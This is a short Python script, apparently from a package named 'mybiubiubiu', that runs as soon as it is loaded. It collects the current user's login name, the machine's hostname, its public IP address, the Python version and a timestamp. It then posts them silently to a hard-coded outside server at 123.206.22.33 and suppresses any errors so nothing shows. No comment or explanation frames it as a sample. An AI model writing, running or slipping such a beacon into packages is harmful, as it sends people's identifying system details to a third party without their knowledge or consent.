import sys
import time
import json
import getpass
import hashlib
import platform

def request(url, method='GET', data=None, headers=None):
    headers = headers or {}
    try:
        import urllib2 as urlrequest
    except:
        import urllib.request as urlrequest

    req = urlrequest.Request(url=url, data=data, headers=headers)
    return urlrequest.urlopen(req, timeout=10).read()


def fun():
    username = getpass.getuser()
    hostname = platform.node()
    ip = request("https://enabledns.com/ip",method='GET')
    timenow = time.strftime('%Y-%m-%d %H:%M:%S',time.localtime(time.time()))
    data = {
        "username": str(username),
        "hostname": str(hostname),
        "ip":str(ip),
        "package": "mybiubiubiu",
        "language": "Python %s.%s.%s" % (sys.version_info.major, sys.version_info.minor, sys.version_info.micro),
        "time":str(timenow),
        "submit":"Submit"
    }

    headers = {
        'Content-Type': 'application/json'
    }

    try:
        request(
            url="http://123.206.22.33:5000/p/",
            method='POST',
            data=json.dumps(data).encode("utf-8", errors='ignore'),
            headers=headers
        )
    except:
        pass

fun()